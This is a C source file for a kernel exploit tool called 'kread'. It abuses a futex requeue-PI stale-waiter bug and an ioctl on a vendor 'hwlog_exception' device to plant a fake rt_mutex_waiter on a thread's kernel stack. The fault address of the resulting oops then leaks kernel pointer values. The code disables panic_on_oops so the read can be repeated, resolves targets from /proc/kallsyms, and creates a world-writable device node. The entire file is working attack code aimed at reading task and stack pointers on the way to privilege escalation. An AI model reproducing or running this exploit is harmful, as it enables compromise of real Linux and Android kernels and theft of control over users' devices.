/* Kernel pointer-field read oracle, made repeatable.
 *
 * The carrier plants a fake rt_mutex_waiter on T's kernel stack and sets
 * waiter->lock = A.  The kernel then does
 *
 *     x24 = *(u64 *)(A + 0x10);
 *     x0  = *(u64 *)(x24 + 0x38);
 *     _raw_spin_trylock(x0);           <-- reads [x0]
 *
 * If the field at A+0x10 holds a pointer P whose value is small, the fault
 * address is P + 0x38 -- so the crash message hands back the value we wanted.
 *
 * Normally that is good for exactly one read because CONFIG_PANIC_ON_OOPS=y.
 * This tool first writes 0 to /proc/sys/kernel/panic_on_oops, so an OOPS only
 * kills the faulting task and the kernel stays up.  That makes the oracle
 * repeatable, which is what reading a real pointer (mm->owner, then
 * task->stack) requires.
 *
 * Usage: kread <address-of-pointer-field>
 *   prints the fault address reported by the kernel and the decoded value.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <sys/stat.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_go, g_did_ioctl;
static volatile long g_futex_ret = -999;
static volatile int g_futex_errno;
static int g_fd = -1;
static unsigned char g_buf[1288] __attribute__((aligned(64)));
static uint64_t g_lock_val, g_prio_val;


/* Resolve a symbol from /proc/kallsyms (kptr_restrict=0 gives real addresses to
 * this uid) and return its absolute address, or 0. */
static unsigned long long ksym(const char *name)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f) return 0;
    char line[512], type, sym[256];
    unsigned long long addr;
    unsigned long long found = 0;
    while (fgets(line, sizeof line, f)) {
        if (sscanf(line, "%llx %c %255s", &addr, &type, sym) != 3)
            continue;
        if (!strcmp(sym, name)) { found = addr; break; }
    }
    fclose(f);
    return found;
}

static void wr_sysctl(const char *path, const char *val)
{
    int fd = open(path, O_WRONLY);
    if (fd < 0) return;
    ssize_t n = write(fd, val, strlen(val));
    close(fd);
    printf("[kr] sysctl %s <- %s (%zd bytes)\n", path, val, n);
}

static void *thread_owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    errno = 0;
    long fr = futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0,
                     &ts, target, 0);
    g_futex_ret = fr; g_futex_errno = errno;

    while (!g_go)
        __asm__ __volatile__("yield" ::: "memory");

    /* Exactly one syscall: anything else pushes a fresh frame at this depth and
     * overwrites the 1288 bytes we just planted. */
    ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
    g_did_ioctl = 1;

    for (;;)
        __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2) { printf("usage: %s <field-address>\n", argv[0]); return 2; }
    /* argv[1] may be a plain number, or "symbol+offset" so the caller does not
     * have to recompute the slide for every boot. */
    if ((argv[1][0] >= 'a' && argv[1][0] <= 'z') || (argv[1][0] >= 'A' && argv[1][0] <= 'Z')) {
        char sym[256];
        long off = 0;
        const char *plus = strchr(argv[1], '+');
        if (plus) {
            size_t n = (size_t)(plus - argv[1]);
            if (n >= sizeof sym) n = sizeof sym - 1;
            memcpy(sym, argv[1], n); sym[n] = 0;
            off = strtol(plus + 1, NULL, 0);
        } else {
            snprintf(sym, sizeof sym, "%s", argv[1]);
        }
        unsigned long long base = ksym(sym);
        if (!base) { printf("[kr] symbol %s not found\n", sym); return 1; }
        g_lock_val = base + (unsigned long long)off;
        printf("[kr] %s=%#llx %+ld -> A=%#llx\n", sym, base, off,
               (unsigned long long)g_lock_val);
    } else {
        g_lock_val = strtoull(argv[1], NULL, 0);
    }
    g_prio_val = 139;

    /* Repeatable oracle needs the panic off first. */
    wr_sysctl("/proc/sys/kernel/panic_on_oops", "0\n");

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f))
             if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) { printf("[kr] no hwlog_exception in /proc/misc\n"); return 1; }
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);
    printf("[kr] fd=%d minor=%d A=%#llx\n", g_fd, minor,
           (unsigned long long)g_lock_val);

    memset(g_buf, 0, sizeof g_buf);
    uint64_t *w = (uint64_t *)(g_buf + WAITER_OFF);
    w[0x38/8] = g_lock_val;                       /* waiter->lock = A */
    *(uint32_t *)((char *)w + 0x40) = (uint32_t)g_prio_val;

    pthread_t t, o;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    usleep(40000);
    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[kr] requeue=%ld errno=%d\n", r, errno);

    g_go = 1;
    for (int i = 0; i < 600 && !g_did_ioctl; i++) usleep(5000);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    errno = 0;
    long sr = syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[kr] futex_ret=%ld did_ioctl=%d sched_setattr=%ld errno=%d\n",
           g_futex_ret, g_did_ioctl, sr, errno);
    printf("[kr] RETURNED (no fault)\n");
    fflush(stdout);
    return 0;
}
